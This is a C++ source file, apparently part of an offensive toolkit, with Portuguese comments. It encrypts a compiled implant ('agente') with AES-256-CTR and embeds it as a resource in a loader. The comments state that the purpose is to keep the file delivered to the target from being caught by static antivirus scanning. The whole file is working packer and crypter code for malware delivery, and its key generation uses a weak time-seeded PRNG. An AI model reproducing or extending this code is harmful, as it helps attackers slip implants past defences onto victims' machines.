// language: C++, file: payload_pack.cpp
// Gera a chave AES-256-CTR da build e cifra o agente compilado:
//   payload.bin     -> [nonce 16][ciphertext], vao como RCDATA no loader
//   payload_key.h   -> chave AES-256 desta build, compilada no loader e no agente
//
// uso:
//   payload_pack --keygen <saida_key.h>
//   payload_pack <entrada> <saida.bin> <saida_key.h>
//
// Sem isto o arquivo entregue ao alvo carrega o agente inteiro em claro, e
// qualquer varredura estatica derruba. Com isto o que existe em disco e um
// exe pequeno, com poucas importacoes, e um blob de entropia alta sem MZ.

#include <cstdio>
#include <cstdlib>
#include <cstdint>
#include <cstring>
#include <ctime>
#include <vector>

#include "stage_crypto.h"

namespace {

std::uint64_t next_state(std::uint64_t s) {
    s ^= s << 13;
    s ^= s >> 7;
    s ^= s << 17;
    return s;
}

std::uint64_t initial_seed() {
    if (const char* fixa = std::getenv("PAYLOAD_SEED")) {
        std::uint64_t seed = std::strtoull(fixa, nullptr, 0) * 2654435761ull;
        seed ^= 0x9E3779B97F4A7C15ull;
        return seed;
    }
    std::uint64_t seed = static_cast<std::uint64_t>(std::time(nullptr)) * 2654435761ull;
    seed ^= static_cast<std::uint64_t>(std::rand()) << 17;
    seed ^= 0x9E3779B97F4A7C15ull;
    return seed;
}

void derive_key(std::uint64_t state, unsigned char key[32]) {
    for (int i = 0; i < 32; ++i) {
        state = next_state(state);
        key[i] = static_cast<unsigned char>(state >> 24);
    }
}

bool write_key_header(const char* path, const unsigned char key[32]) {
    std::FILE* header = std::fopen(path, "wb");
    if (!header) return false;
    std::fprintf(header, "// gerado por payload_pack: chave AES-256-CTR desta build\n");
    std::fprintf(header, "#ifndef PAYLOAD_KEY_H\n#define PAYLOAD_KEY_H\n");
    std::fprintf(header, "static const unsigned char kPayloadKey[32] = {");
    for (int i = 0; i < 32; ++i) {
        std::fprintf(header, "0x%02X,", key[i]);
    }
    std::fprintf(header, "};\n");
    std::fprintf(header, "#endif\n");
    std::fclose(header);
    return true;
}

bool read_key_header(const char* path, unsigned char key[32]) {
    std::FILE* header = std::fopen(path, "rb");
    if (!header) return false;
    std::fseek(header, 0, SEEK_END);
    const long size = std::ftell(header);
    std::fseek(header, 0, SEEK_SET);
    if (size <= 0 || size > 4096) {
        std::fclose(header);
        return false;
    }
    std::vector<char> text(static_cast<size_t>(size) + 1, 0);
    if (std::fread(text.data(), 1, static_cast<size_t>(size), header) != static_cast<size_t>(size)) {
        std::fclose(header);
        return false;
    }
    std::fclose(header);
    const char* begin = std::strstr(text.data(), "kPayloadKey");
    if (!begin) return false;
    int count = 0;
    for (const char* p = begin; *p && count < 32; ++p) {
        if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X')) {
            unsigned int byte = 0;
            if (std::sscanf(p + 2, "%2x", &byte) == 1) {
                key[count++] = static_cast<unsigned char>(byte);
                p += 3;
            }
        }
    }
    return count == 32;
}

}  // namespace

int main(int argc, char** argv) {
    if (argc >= 3 && std::strcmp(argv[1], "--keygen") == 0) {
        unsigned char key[32];
        derive_key(initial_seed(), key);
        if (!write_key_header(argv[2], key)) {
            std::printf("nao criou %s\n", argv[2]);
            return 1;
        }
        std::printf("chave AES-256 gerada -> %s\n", argv[2]);
        return 0;
    }

    if (argc < 4) {
        std::printf("uso: payload_pack --keygen <saida.h>\n");
        std::printf("     payload_pack <entrada> <saida.bin> <saida_key.h>\n");
        return 1;
    }

    std::FILE* in = std::fopen(argv[1], "rb");
    if (!in) {
        std::printf("nao abriu %s\n", argv[1]);
        return 1;
    }
    std::fseek(in, 0, SEEK_END);
    const long length = std::ftell(in);
    std::fseek(in, 0, SEEK_SET);
    if (length <= 0) {
        std::fclose(in);
        return 1;
    }
    std::vector<unsigned char> data(static_cast<size_t>(length));
    if (std::fread(data.data(), 1, data.size(), in) != data.size()) {
        std::fclose(in);
        return 1;
    }
    std::fclose(in);

    // A chave e gerada uma vez por build (--keygen) ANTES de compilar o agente;
    // aqui so lemos ela de volta para cifrar. Sem arquivo, gera e escreve.
    unsigned char key[32];
    if (!read_key_header(argv[3], key)) {
        derive_key(initial_seed(), key);
        if (!write_key_header(argv[3], key)) {
            std::printf("nao criou %s\n", argv[3]);
            return 1;
        }
    }

    // nonce: da mesma sequencia deterministica quando PAYLOAD_SEED existe;
    // senao unico por build (relogio + rand).
    std::uint64_t state = initial_seed();
    if (const char* fixa = std::getenv("PAYLOAD_SEED")) {
        state = std::strtoull(fixa, nullptr, 0) * 0x9E3779B97F4A7C15ull;
        state ^= 0xC2B2AE3D27D4EB4Full;
    }
    unsigned char nonce[16];
    for (int i = 0; i < 16; ++i) {
        state = next_state(state);
        nonce[i] = static_cast<unsigned char>(state >> 32);
    }
    stage_crypto::aes256_ctr(data.data(), data.size(), key, nonce);

    std::FILE* out = std::fopen(argv[2], "wb");
    if (!out) {
        std::printf("nao criou %s\n", argv[2]);
        return 1;
    }
    std::fwrite(nonce, 1, sizeof(nonce), out);
    std::fwrite(data.data(), 1, data.size(), out);
    std::fclose(out);

    std::printf("payload: %ld bytes -> %s (nonce 16 + AES-256-CTR)\n", length, argv[2]);
    return 0;
}
